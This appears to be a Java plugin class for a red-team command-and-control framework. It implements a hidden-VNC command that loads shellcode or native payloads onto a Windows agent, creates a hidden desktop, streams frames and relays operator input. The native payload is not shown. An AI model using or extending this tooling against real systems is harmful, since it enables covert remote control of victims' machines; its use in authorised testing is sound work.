package com.example.tuoni.command.hvnc;

import com.shelldot.tuoni.plugin.sdk.command.CommandContext;
import com.shelldot.tuoni.plugin.sdk.command.CommandStatus;
import com.shelldot.tuoni.plugin.sdk.command.ExecUnit;
import com.shelldot.tuoni.plugin.sdk.command.ExecUnitCommand;
import com.shelldot.tuoni.plugin.sdk.command.ExecUnitType;
import com.shelldot.tuoni.plugin.sdk.command.ShellcodeCommand;
import com.shelldot.tuoni.plugin.sdk.command.result.CommandResultCollection;
import com.shelldot.tuoni.plugin.sdk.command.result.CommandResultEditor;
import com.shelldot.tuoni.plugin.sdk.common.AgentInfo;
import com.shelldot.tuoni.plugin.sdk.common.AgentMetadata;
import com.shelldot.tuoni.plugin.sdk.common.Architecture;
import com.shelldot.tuoni.plugin.sdk.common.PluginIpcType;
import com.shelldot.tuoni.plugin.sdk.common.ShellCodeWithConf;
import com.shelldot.tuoni.plugin.sdk.common.configuration.Configuration;
import com.shelldot.tuoni.plugin.sdk.common.exceptions.CommandUpdateUnsupportedException;
import com.shelldot.tuoni.plugin.sdk.common.exceptions.ExecutionException;
import com.shelldot.tuoni.plugin.sdk.common.exceptions.SerializationException;
import com.shelldot.tuoni.plugin.sdk.common.exceptions.ValidationException;
import java.nio.ByteBuffer;
import java.nio.charset.CharacterCodingException;
import java.nio.charset.CodingErrorAction;
import java.nio.charset.StandardCharsets;
import java.util.Set;

/**
 * HVNC command implementation.
 *
 * <p>This is an ongoing/streaming command. The native exec-unit creates a hidden
 * Windows desktop, launches a process on it, and enters a capture loop that sends
 * dirty-rect VNC frames back as UTF-8 JSON via sendResult. The operator can inject
 * mouse, keyboard, and launch events through command updates.</p>
 *
 * <p>Windows-only. No Linux support — hidden desktops are a Windows concept.</p>
 */
public class HvncCommand implements ExecUnitCommand, ShellcodeCommand {

  private static final int MAX_FRAMES = 10;
  private static final String SHELLCODE_RESOURCE = "/command-hvnc.shellcode";
  private final AgentInfo agentInfo;
  private final HvncConfiguration hvncConfiguration;

  public HvncCommand(
      int commandId,
      AgentInfo agentInfo,
      HvncConfiguration hvncConfiguration,
      CommandContext commandContext) {
    this.agentInfo = agentInfo;
    this.hvncConfiguration = hvncConfiguration;
  }

  @Override
  public Set<ExecUnitType> getSupportedExecUnitTypes() {
    return supportedTypes(agentInfo.getLatestMetadata());
  }

  @Override
  public ExecUnit generateExecUnit(ExecUnitType type, String pipeName)
      throws SerializationException, ValidationException {
    AgentMetadata metadata = agentInfo.getLatestMetadata();
    if (!supportedTypes(metadata).contains(type)) {
      throw new SerializationException(
          "Unsupported execution unit type " + type + " for agent " + metadata);
    }
    String resource = switch (type) {
      case SHELLCODE_NATIVE -> SHELLCODE_RESOURCE;
      case DOTNET_DLL -> "/command-hvnc.dotnet_dll";
      case DOTNET_EXE -> "/command-hvnc.dotnet_exe";
      case NATIVE_LIB -> metadata.processArch() == Architecture.X86
          ? "/command-hvnc.native32_dll" : "/command-hvnc.native64_dll";
    };
    return ExecUnit.builder()
        .code(type == ExecUnitType.SHELLCODE_NATIVE
            ? ShellcodeResource.load(getClass(), resource, pipeName)
            : ShellcodeResource.read(getClass(), resource))
        .type(type)
        .ipcType(PluginIpcType.NAMED_PIPE)
        .configuration(serializeConfiguration())
        .entrypoint(switch (type) {
          case DOTNET_DLL -> ShellcodeResource.dllEntrypoint(getClass(), resource);
          case NATIVE_LIB -> "start";
          default -> null;
        })
        .build();
  }

  @Override
  public ShellCodeWithConf generateShellCode(String pipeName, AgentMetadata latestAgentMetadata)
      throws SerializationException, ValidationException {
    if (!supportedTypes(latestAgentMetadata).contains(ExecUnitType.SHELLCODE_NATIVE)) {
      throw new SerializationException("Unsupported shellcode agent: " + latestAgentMetadata);
    }
    return new ShellCodeWithConf(
        ShellcodeResource.load(getClass(), SHELLCODE_RESOURCE, pipeName),
        serializeConfiguration(),
        PluginIpcType.NAMED_PIPE);
  }

  private ByteBuffer serializeConfiguration() {
    return hvncConfiguration.toPayload();
  }

  /**
   * Windows-only. HVNC requires the Win32 desktop API — no Linux support.
   */
  static Set<ExecUnitType> supportedTypes(AgentMetadata metadata) {
    if (metadata == null || metadata.os() == null) {
      return Set.of();
    }
    return switch (metadata.os()) {
      case WINDOWS -> (metadata.processArch() == Architecture.X86
              || metadata.processArch() == Architecture.X64)
          ? Set.of(ExecUnitType.SHELLCODE_NATIVE, ExecUnitType.DOTNET_DLL,
              ExecUnitType.DOTNET_EXE, ExecUnitType.NATIVE_LIB)
          : Set.of();
      default -> Set.of();
    };
  }

  @Override
  public void parseResult(
      ByteBuffer buffer,
      boolean isFinalResult,
      CommandResultCollection previousResult,
      CommandResultEditor editor)
      throws SerializationException {
    // Empty final notification preserves accumulated output.
    if (!buffer.hasRemaining()) {
      return;
    }
    // The native exec-unit sends complete UTF-8 JSON strings: status messages
    // and VNC frame data. Decode strictly, append with a newline separator
    // between successive frames for readability.
    final String text;
    try {
      text = StandardCharsets.UTF_8.newDecoder()
          .onMalformedInput(CodingErrorAction.REPORT)
          .onUnmappableCharacter(CodingErrorAction.REPORT)
          .decode(buffer.asReadOnlyBuffer()).toString();
    } catch (CharacterCodingException error) {
      throw new SerializationException("HVNC output must be valid UTF-8.", error);
    }
    final String newText = text;
    editor.updateTextResult("output", prev -> {
      String accumulated = (prev != null && !prev.isEmpty()) ? prev + "\n" + newText : newText;
      String[] lines = accumulated.split("\n");
      if (lines.length <= MAX_FRAMES) return accumulated;
      int lastFull = -1;
      for (int i = lines.length - 1; i >= 0; i--) {
        if (lines[i].contains("\"t\":\"full\"")) { lastFull = i; break; }
      }
      int start = lastFull >= 0 ? lastFull : lines.length - MAX_FRAMES;
      StringBuilder sb = new StringBuilder();
      for (int i = start; i < lines.length; i++) {
        if (sb.length() > 0) sb.append("\n");
        sb.append(lines[i]);
      }
      return sb.toString();
    });
    editor.commit();
  }

  /**
   * Accept mouse, keyboard, and launch updates while the HVNC session is running.
   *
   * <p>The update JSON is validated on the Java side, then forwarded as UTF-8
   * to the native update callback which parses and dispatches it.</p>
   */
  @Override
  public ByteBuffer serializeCommandUpdate(Configuration updateConfiguration)
      throws SerializationException, ValidationException, CommandUpdateUnsupportedException {
    HvncUpdateConfiguration update =
        HvncUpdateConfiguration.fromConfiguration(updateConfiguration);
    return update.toPayload();
  }

  @Override
  public void markStatus(CommandStatus status) {
    // No Java-side state to track. The native exec-unit owns the hidden desktop
    // lifecycle and handles cleanup on terminal transitions.
  }

  @Override
  public void forceStop() throws ExecutionException {
    // No Java-side resources to release. The native exec-unit receives the stop
    // signal via the IPC 0x3f message and cleans up the hidden desktop, terminating
    // all processes it launched before sending terminal completion.
  }
}
